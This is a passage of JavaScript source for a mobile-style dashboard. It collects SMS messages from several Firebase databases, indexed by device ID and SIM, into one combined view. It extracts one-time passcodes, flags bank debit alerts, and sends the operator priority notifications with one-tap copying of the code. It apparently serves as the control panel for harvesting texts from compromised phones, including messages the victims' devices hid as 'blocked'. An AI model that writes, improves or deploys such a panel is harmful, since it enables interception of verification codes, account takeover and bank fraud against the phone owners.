                        if (typeof s !== 'object' || s === null) return;
                        extracted.push({ _id: 'db_' + db.name + '_' + id, deviceId: s.uniqueid || deviceId, message: s.body || '', sender: s.sender || s.senderNumber || '', sim: 'Unknown', time: s.timestamp || '', timestamp: typeof s.timestamp === 'string' ? new Date(s.timestamp).getTime() : (s.timestamp || 0), dbName: db.name });
                      });
                    }
                  }
                } catch(e){}
              })
            );
          }
        }
      } else if (isV3) {
        // V3: user_sms/{deviceId}/{pushId}
        const devRes = await fetch(baseUrl + '/user_sms.json?shallow=true', { signal: ctrl.signal, cache: 'no-store' });
        if (devRes.ok) {
          const devKeys = await devRes.json();
          if (devKeys && typeof devKeys === 'object') {
            const devIds = Object.keys(devKeys).slice(0, 3); // limit to 3 active devices to be super fast
            await Promise.all(
              devIds.map(async (deviceId) => {
                try {
                  const res = await fetch(`${baseUrl}/user_sms/${deviceId}.json?orderBy="$key"&limitToLast=20`, { signal: ctrl.signal, cache: 'no-store' });
                  if (res.ok) {
                    const pushes = await res.json();
                    if (pushes && typeof pushes === 'object') {
                      Object.entries(pushes).forEach(([id, s]) => {
                        if (typeof s !== 'object' || s === null) return;
                        extracted.push({ _id: 'db_' + db.name + '_' + id, deviceId, message: s.body || '', sender: s.sender || '', sim: s.sim_number || 'Unknown', time: s.date || '', timestamp: s.timestamp || 0, dbName: db.name });
                      });
                    }
                  }
                } catch(e){}
              })
            );
          }
        }
      } else if (isV2) {
        // V2: All_Users/Data/sms or All_Users/sms
        const res = await fetch(baseUrl + '/All_Users.json', { signal: ctrl.signal, cache: 'no-store' });
        if (res.ok) {
          const allUsers = await res.json();
          if (allUsers && typeof allUsers === 'object') {
            const smMap = allUsers.Data?.sms || allUsers.sms || {};
            Object.entries(smMap).forEach(([deviceId, pushes]) => {
              if (typeof pushes !== 'object' || pushes === null) return;
              Object.entries(pushes).forEach(([id, s]) => {
                if (typeof s !== 'object' || s === null) return;
                extracted.push({ _id: 'db_' + db.name + '_' + id, deviceId, message: s.body || '', sender: s.sender || '', sim: 'Unknown', time: s.receivedDate || '', timestamp: new Date(s.receivedDate || 0).getTime(), dbName: db.name });
              });
            });
            const blockedMap = allUsers.Data?.blocked || allUsers.blocked || {};
            Object.entries(blockedMap).forEach(([deviceId, pushes]) => {
              if (typeof pushes !== 'object' || pushes === null) return;
              Object.entries(pushes).forEach(([id, s]) => {
                if (typeof s !== 'object' || s === null) return;
                extracted.push({ _id: 'db_' + db.name + '_blk_' + id, deviceId, message: `[BLOCKED] ${s.body || ''}`, sender: s.sender || '', sim: 'Unknown', time: s.receivedDate || '', timestamp: new Date(s.receivedDate || 0).getTime(), dbName: db.name });
              });
            });
          }
        }
      } else {
        // V1: sms/{deviceId}/{pushId} or flat sms/{pushId}
        const devRes = await fetch(baseUrl + '/sms.json?shallow=true', { signal: ctrl.signal, cache: 'no-store' });
        if (devRes.ok) {
          const devKeys = await devRes.json();
          if (devKeys && typeof devKeys === 'object') {
            const devIds = Object.keys(devKeys);
            const firstKey = devIds[0] || '';
            
            // If flat V1 database structure (keys start with '-')
            if (firstKey.startsWith('-')) {
              const res = await fetch(`${baseUrl}/sms.json?orderBy="$key"&limitToLast=150`, { signal: ctrl.signal, cache: 'no-store' });
              if (res.ok) {
                const flatData = await res.json();
                if (flatData && typeof flatData === 'object') {
                  Object.entries(flatData).forEach(([id, s]) => {
                    if (typeof s !== 'object' || s === null) return;
                    extracted.push({
                      _id: 'db_' + db.name + '_' + id,
                      deviceId: s.deviceId || 'Unknown',
                      message: s.message || '',
                      sender: s.sender || '',
                      sim: s.sim || 'Unknown',
                      time: s.time || '',
                      timestamp: s.timestamp || 0,
                      dbName: db.name
                    });
                  });
                }
              }
            } else {
              // Grouped V1 database structure
              const devIdsSliced = devIds.slice(0, 3); // limit to 3 active devices to be super fast
              await Promise.all(
                devIdsSliced.map(async (deviceId) => {
                  try {
                    const res = await fetch(`${baseUrl}/sms/${deviceId}.json?orderBy="$key"&limitToLast=20`, { signal: ctrl.signal, cache: 'no-store' });
                    if (res.ok) {
                      const pushes = await res.json();
                      if (pushes && typeof pushes === 'object') {
                        Object.entries(pushes).forEach(([id, s]) => {
                          if (typeof s !== 'object' || s === null) return;
                          extracted.push({ _id: 'db_' + db.name + '_' + id, deviceId: s.deviceId || deviceId || '', message: s.message || '', sender: s.sender || '', sim: s.sim || '', time: s.time || '', timestamp: s.timestamp || 0, dbName: db.name });
                        });
                      }
                    }
                  } catch(e){}
                })
              );
            }
          }
        }
      }

      clearTimeout(dbTimeout);
      return extracted;
    } catch (e) {
      clearTimeout(dbTimeout);
      fetchedCount++;
      failedDbs.push(db.name);
      console.warn(`[db sync] failed to fetch SMS from ${db.name}: ${e.name === 'AbortError' ? 'TIMEOUT' : e.message}`);
      if (countLabel) countLabel.textContent = `Fetched ${fetchedCount}/${dbConfigs.length} databases... (${db.name} failed)`;
      return [];
    }
  });

  const results = await Promise.all(promises);
  results.forEach(arr => aggregatedSms.push(...arr));

  aggregatedSms.sort((a, b) => b.timestamp - a.timestamp);
  aggregatedSms = aggregatedSms.slice(0, 90); // Keep only the latest 90 SMS globally
  
  allDbSmsList = aggregatedSms;
  allsmsPage = 1;
  filterAllSms();

  // Show summary toast
  const successCount = dbConfigs.length - failedDbs.length;
  if (failedDbs.length > 0) {
    toast(`⚠️ Loaded ${aggregatedSms.length} SMS from ${successCount}/${dbConfigs.length} DBs. Failed: ${failedDbs.join(', ')}`, 'red');
  } else {
    toast(`✅ Loaded ${aggregatedSms.length} SMS from all ${dbConfigs.length} databases`, 'green');
  }
}

function filterAllSms() {
  const s = (document.getElementById('allsms-search')?.value || '').toLowerCase();
  const dbName = document.getElementById('allsms-db-filter')?.value || '';
  const readFilter = document.getElementById('allsms-read-filter')?.value || '';

  filteredAllDbSms = allDbSmsList.filter(m => {
    let matchTxt = true;
    if (s) {
      matchTxt = [m.sender, m.message, m.sim, m.deviceId, m.dbName]
        .some(v => v && v.toLowerCase().includes(s));
    }
    
    let matchDb = true;
    if (dbName && m.dbName !== dbName) matchDb = false;

    let matchRead = true;
    if (readFilter) {
      const isRd = isSmsRead(m._id);
      if (readFilter === 'unread' && isRd) matchRead = false;
      if (readFilter === 'read' && !isRd) matchRead = false;
    }

    return matchTxt && matchDb && matchRead;
  });

  allsmsPage = 1;
  renderAllSmsTable();
}

function renderAllSmsTable() {
  const total = filteredAllDbSms.length, start = (allsmsPage - 1) * PAGE, end = Math.min(start + PAGE, total);
  const unreadInFilter = filteredAllDbSms.filter(m => !isSmsRead(m._id)).length;
  set('allsms-count', `Showing ${start + 1}–${end} of ${total} combined messages · ${unreadInFilter} unread`);
  set('b-allsms', unreadInFilter > 99 ? '99+' : unreadInFilter);
  
  const pageArr = filteredAllDbSms.slice(start, end);
  const tbody = document.getElementById('allsms-tbody');
  
  if (pageArr.length === 0) {
    tbody.innerHTML = '<tr><td colspan="8" style="text-align:center;padding:30px;color:#4a6180">No results found</td></tr>';
  } else {
    tbody.innerHTML = pageArr.map(m => {
      const read = isSmsRead(m._id);
      return `<tr class="${read ? 'sms-row-read' : 'sms-row-unread'}" onclick="showSmsModal('${escapeJsString(m._id)}')" style="cursor:pointer">
        <td data-label="Status" style="padding-left:12px">
          <span class="sms-status-dot ${read ? 'dot-read' : 'dot-unread'}" title="${read ? 'Read' : 'Unread'}"></span>
        </td>
        <td data-label="Server"><span class="badge badge-purple" style="font-size:10px;text-transform:none">${safeText(m.dbName)}</span></td>
        <td data-label="Time" class="td-muted" style="white-space:nowrap">${safeText(m.time || fmtTs(m.timestamp))}</td>
        <td data-label="Sender"><strong style="font-size:12px;color:${read ? 'var(--text-muted)' : 'var(--text-pri)'}">${safeText(m.sender)}</strong></td>
        <td data-label="Message" data-full="true" class="td-msg" title="${escapeAttr(m.message)}" style="color:${read ? 'var(--text-muted)' : 'var(--text-sec)'}">${highlightOTP(m.message)}</td>
        <td data-label="SIM" class="td-mono" style="font-size:11px">${safeText(m.sim)}</td>
        <td data-label="Device ID" class="td-id" title="${escapeAttr(m.deviceId)}">${safeText(m.deviceId)}</td>
        <td>
          <button class="btn-read-toggle ${read ? 'btn-mark-unread' : 'btn-mark-read'}" onclick="event.stopPropagation(); toggleRead('${escapeJsString(m._id)}')" title="${read ? 'Mark as unread' : 'Mark as read'}">${read ? '📨 Unread' : '📧 Read'}</button>
        </td>
      </tr>`;
    }).join('');
  }
  renderPages('allsms-pages', total, allsmsPage, 'AllSms');
}

function markAllDbSmsReadVisible() {
  const start = (allsmsPage - 1) * PAGE;
  const end = Math.min(start + PAGE, filteredAllDbSms.length);
  const pageElements = filteredAllDbSms.slice(start, end);
  let changed = false;
  pageElements.forEach(m => {
    if (!isSmsRead(m._id)) {
      markRead(m._id);
      changed = true;
    }
  });
  if (changed) {
    renderAllSmsTable();
    toast('✓ Marked all visible messages on this page as read');
  }
}

const originalToggleRead = window.toggleRead;
window.toggleRead = (id) => {
  if (typeof originalToggleRead === 'function') {
    let r = JSON.parse(localStorage.getItem('read_sms') || '[]');
    if (r.includes(id)) r = r.filter(x => x !== id); else r.push(id);
    localStorage.setItem('read_sms', JSON.stringify(r));
    
    // Updates
    const view = document.querySelector('.view.active');
    if (view && view.id === 'view-allsms') {
       renderAllSmsTable();
    } else {
       if (typeof renderSmsTable === 'function') renderSmsTable();
    }
  }
};

const originalShowSmsModal = window.showSmsModal;
window.showSmsModal = (id) => {
   let r = JSON.parse(localStorage.getItem('read_sms') || '[]');
   if (!r.includes(id)) {
      r.push(id);
      localStorage.setItem('read_sms', JSON.stringify(r));
   }
   
   let msg = null;
   const view = document.querySelector('.view.active');
   if (view && view.id === 'view-allsms') {
       msg = allDbSmsList.find(m => String(m._id) === String(id));
       renderAllSmsTable();
   } else {
       msg = smsList.find(m => String(m._id) === String(id));
       if(typeof renderSmsTable === 'function') renderSmsTable();
   }

   if(!msg) return;

   document.getElementById('modal-title').innerHTML = `💬 SMS from ${safeText(msg.sender)} ${msg.dbName ? `<span class="badge badge-purple" style="font-size:11px;vertical-align:middle;margin-left:8px">${safeText(msg.dbName)}</span>` : ''}`;
   document.getElementById('modal-subtitle').textContent = displayText(msg.time || fmtTs(msg.timestamp));

   document.getElementById('modal-body').innerHTML = `
      <div style="background:var(--bg-sec); padding:16px; border-radius:8px; font-size:15px; line-height:1.6; color:var(--text); white-space:pre-wrap; word-break:break-word; border:1px solid var(--border);">${highlightOTP(msg.message)}</div>
      <div style="margin-top:16px; display:flex; gap:10px; font-size:13px; color:var(--text-muted)">
         <div style="background:var(--bg-ter); padding:8px 12px; border-radius:6px; border:1px solid var(--border)"><strong>Device ID:</strong> <span class="td-mono" style="color:var(--text-sec)">${safeText(msg.deviceId)}</span></div>
         <div style="background:var(--bg-ter); padding:8px 12px; border-radius:6px; border:1px solid var(--border)"><strong>SIM:</strong> ${safeText(msg.sim)}</div>
      </div>
   `;
   
   // We must call openModal() from app.js to animate it open properly
   if (typeof openModal === 'function') openModal();
};

window.filterAllSms = filterAllSms;
window.loadAllDatabasesSms = loadAllDatabasesSms;
window.markAllDbSmsReadVisible = markAllDbSmsReadVisible;

// ═══════════════════════════════════════════════════════════════
// ANDROID-NATIVE FEATURES
// Push Notifications, Security, Haptics, Ripple, PTR
// Optimized for Redmi Note 12 Pro (AMOLED 120Hz)
// ═══════════════════════════════════════════════════════════════

// ─── Service Worker Registration ─────────────────────────
let swRegistration = null;

async function registerServiceWorker() {
  if (!('serviceWorker' in navigator)) return;
  try {
    swRegistration = await navigator.serviceWorker.register('/sw.js', { scope: '/' });
    console.log('[SW] Registered:', swRegistration.scope);

    // Request notification permission
    if ('Notification' in window && Notification.permission === 'default') {
      const perm = await Notification.requestPermission();
      console.log('[Notification] Permission:', perm);
    }
  } catch (err) {
    console.warn('[SW] Registration failed:', err);
  }
}

// ─── Push Notification to System Tray ─────────────────────
function sendSystemNotification(title, body, tag, priority, otpCode) {
  // Try Service Worker notification first (works in background)
  if (swRegistration && swRegistration.active) {
    swRegistration.active.postMessage({
      type: 'SHOW_NOTIFICATION',
      title: title,
      body: body,
      tag: tag || 'sms-' + Date.now(),
      priority: priority || 'normal',
      url: '/#sms'
    });
    return;
  }

  // Fallback to Notification API
  if ('Notification' in window && Notification.permission === 'granted') {
    const notif = new Notification(title, {
      body: body,
      icon: '/logo.jpg',
      badge: '/logo.jpg',
      tag: tag || 'sms-' + Date.now(),
      vibrate: priority === 'high' ? [300, 150, 300, 150, 300] : [200, 100, 200],
      requireInteraction: priority === 'high',
      silent: false
    });

    notif.onclick = () => {
      window.focus();
      switchView('sms', null);
      notif.close();
    };
  }
}

// ─── In-App Notification Banner (Android Heads-Up Style) ──
let notifTimeout = null;
let notifDismissTimeout = null;

function showInAppNotification(title, body, otpCode, onTap) {
  const banner = document.getElementById('app-notification');
  if (!banner) return;

  // Set content
  document.getElementById('notif-title').textContent = title;
  document.getElementById('notif-body').textContent = body;
  document.getElementById('notif-time').textContent = new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });

  const otpEl = document.getElementById('notif-otp');
  if (otpCode) {
    otpEl.textContent = otpCode;
    otpEl.style.display = 'inline-block';
  } else {
    otpEl.style.display = 'none';
  }

  // Store tap handler
  banner._onTap = onTap;

  // Clear previous timers
  if (notifTimeout) clearTimeout(notifTimeout);
  if (notifDismissTimeout) clearTimeout(notifDismissTimeout);

  // Show with animation
  banner.classList.remove('dismissing');
  banner.classList.add('visible');

  // Vibrate (Android)
  if (navigator.vibrate) {
    navigator.vibrate(otpCode ? [200, 100, 200, 100, 200] : [100, 50, 100]);
  }

  // Play alert sound for priority
  if (otpCode) playAlert();

  // Auto-dismiss after 8 seconds
  notifTimeout = setTimeout(() => {
    banner.classList.add('dismissing');
    notifDismissTimeout = setTimeout(() => {
      banner.classList.remove('visible', 'dismissing');
    }, 300);
  }, 8000);
}

window.handleNotificationTap = function () {
  const banner = document.getElementById('app-notification');
  if (!banner) return;

  // Copy OTP if present
  const otpEl = document.getElementById('notif-otp');
  if (otpEl && otpEl.style.display !== 'none' && otpEl.textContent) {
    copyToClipboard(otpEl.textContent, 'OTP Code');
  }

  // Execute tap handler
  if (banner._onTap) banner._onTap();

  // Dismiss
  banner.classList.add('dismissing');
  setTimeout(() => banner.classList.remove('visible', 'dismissing'), 300);

  if (notifTimeout) clearTimeout(notifTimeout);
};

window.dismissNotification = function() {
  const banner = document.getElementById('app-notification');
  if (!banner) return;
  banner.classList.add('dismissing');
  setTimeout(() => banner.classList.remove('visible', 'dismissing'), 300);
  if (notifTimeout) clearTimeout(notifTimeout);
};

// ─── Enhanced OTP/Priority SMS Detection & Notification ───
const _origCheckNewDataEvents = checkNewDataEvents;
function androidCheckNewDataEvents() {
  // Check for new SMS with OTP
  if (lastSmsCount !== -1 && smsList.length > lastSmsCount) {
    const newMessages = smsList.slice(0, smsList.length - lastSmsCount);

    newMessages.forEach(m => {
      const msg = (m.message || '').toUpperCase();
      const isOTP = msg.includes('OTP') || msg.includes('CODE') || msg.includes('VERIFICATION');
      const isDebit = msg.includes('DEBIT') || msg.includes('DEBITED') || msg.includes('WITHDRAWN');
      const otpMatch = m.message.match(/\b(\d{4,8})\b/);

      if (isOTP || isDebit || otpMatch) {
        const otpCode = otpMatch ? otpMatch[1] : null;
        const title = isOTP ? '🔑 OTP Received!' : isDebit ? '💸 Debit Alert!' : '📩 Priority SMS';
        const body = `From: ${m.sender}\n${m.message.substring(0, 120)}`;

        // In-app notification banner
        showInAppNotification(title, body, otpCode, () => {
          switchView('sms', null);
        });

        // System notification (notification panel)
        sendSystemNotification(
          title,
          `${m.sender}: ${m.message.substring(0, 100)}`,
          'otp-' + m._id,
          'high',
          otpCode
        );
      }
    });
  }

  // Call original check
  _origCheckNewDataEvents.call(this);
}

// Override the data events checker
checkNewDataEvents = androidCheckNewDataEvents;

// ─── Material Ripple Effect ───────────────────────────────
function createRipple(event) {
  const target = event.currentTarget;
  if (!target) return;

  const existing = target.querySelector('.ripple-effect');
  if (existing) existing.remove();

  const rect = target.getBoundingClientRect();
  const size = Math.max(rect.width, rect.height) * 2;
  const x = event.touches ? event.touches[0].clientX - rect.left - size / 2 : event.clientX - rect.left - size / 2;
  const y = event.touches ? event.touches[0].clientY - rect.top - size / 2 : event.clientY - rect.top - size / 2;

  const ripple = document.createElement('span');
  ripple.className = 'ripple-effect';
  ripple.style.width = ripple.style.height = size + 'px';
  ripple.style.left = x + 'px';
  ripple.style.top = y + 'px';

  target.style.position = target.style.position || 'relative';
  target.style.overflow = 'hidden';
  target.appendChild(ripple);

  setTimeout(() => ripple.remove(), 600);
}

function initRippleEffects() {
  const selectors = '.stat-card, .device-card, .nav-item, .bottom-nav-item, .btn-refresh, .btn-view, .btn-premium, .list-row, .modal-info-item';
  document.querySelectorAll(selectors).forEach(el => {
    el.removeEventListener('touchstart', createRipple);
    el.addEventListener('touchstart', createRipple, { passive: true });
  });

  // Use MutationObserver for dynamically added elements
  const observer = new MutationObserver(() => {
    document.querySelectorAll(selectors).forEach(el => {
      if (!el._rippleInit) {
        el._rippleInit = true;
        el.addEventListener('touchstart', createRipple, { passive: true });
      }
    });
  });
  observer.observe(document.body, { childList: true, subtree: true });
}

// ─── Pull to Refresh ──────────────────────────────────────
let ptrStartY = 0;
let ptrActive = false;

function initPullToRefresh() {
  const mainContent = document.querySelector('.main-content');
  if (!mainContent) return;

  mainContent.addEventListener('touchstart', (e) => {
    const view = document.querySelector('.view.active');
    if (view && view.scrollTop <= 0) {
      ptrStartY = e.touches[0].clientY;
      ptrActive = true;
    }
  }, { passive: true });

  mainContent.addEventListener('touchmove', (e) => {
    if (!ptrActive) return;
    const diff = e.touches[0].clientY - ptrStartY;
    const indicator = document.getElementById('ptr-indicator');
    if (diff > 60 && indicator) {
      indicator.classList.add('visible');
    }
  }, { passive: true });

  mainContent.addEventListener('touchend', () => {
    if (!ptrActive) return;
    ptrActive = false;
    const indicator = document.getElementById('ptr-indicator');
    if (indicator && indicator.classList.contains('visible')) {
      indicator.classList.add('spinning');
      loadData().finally(() => {
        setTimeout(() => {
          indicator.classList.remove('visible', 'spinning');
        }, 500);
      });
    }
  }, { passive: true });
}

// ─── App Security — Minimal (no aggressive lock/blur) ─────
// NOTE: Disabled aggressive lock + blur because they were causing:
// - Dashboard not opening on resume
// - Login session lost on app switch
// - UI flickering on login page
// - Server switching broken
// The real screenshot protection is via FLAG_SECURE in the native Android code.

let appLocked = false;
let lockTimeout = null;

function lockApp() {
  // Disabled - was causing dashboard/login issues
}

window.unlockApp = function () {
  appLocked = false;
  const overlay = document.getElementById('security-overlay');
  if (overlay) overlay.classList.remove('active');
  if (navigator.vibrate) navigator.vibrate(30);
};

function initSecurityFeatures() {
  // Minimal security: only log visibility changes, no locking or blurring
  document.addEventListener('visibilitychange', () => {
    if (!document.hidden) {
      // App came back to foreground - ensure UI is clean
      document.body.style.filter = '';
      const overlay = document.getElementById('security-overlay');
      if (overlay) overlay.classList.remove('active');
    }
  });
}

// ─── Haptic Feedback Helper ───────────────────────────────
function hapticFeedback(type) {
  if (!navigator.vibrate) return;
  switch (type) {
    case 'light': navigator.vibrate(10); break;
    case 'medium': navigator.vibrate(25); break;
    case 'heavy': navigator.vibrate(50); break;
    case 'success': navigator.vibrate([20, 50, 20]); break;
    case 'error': navigator.vibrate([50, 30, 50, 30, 50]); break;
    default: navigator.vibrate(15);
  }
}

// ─── Android Toast (Snackbar style) Override ──────────────
const _origToast = toast;
function androidToast(msg, color) {
  _origToast(msg, color);
  hapticFeedback(color === 'red' ? 'error' : color === 'green' ? 'success' : 'light');
}
// Override global toast
window.toast = androidToast;

// ─── Initialize All Android Features ──────────────────────
function initAndroidFeatures() {
  registerServiceWorker();
  initRippleEffects();
  initPullToRefresh();
  initSecurityFeatures();

  // Listen for SW notification clicks
  navigator.serviceWorker?.addEventListener('message', (event) => {
    if (event.data?.type === 'notification-click') {
      switchView('sms', null);
    }
  });

  console.log('[Android] All native features initialized');
}

// Run after DOM is ready
if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', initAndroidFeatures);
} else {
  initAndroidFeatures();
}

// Export new functions
Object.assign(window, {
  showInAppNotification,
  sendSystemNotification,
  hapticFeedback,
  lockApp,
  unlockApp: window.unlockApp,
  handleNotificationTap: window.handleNotificationTap
});
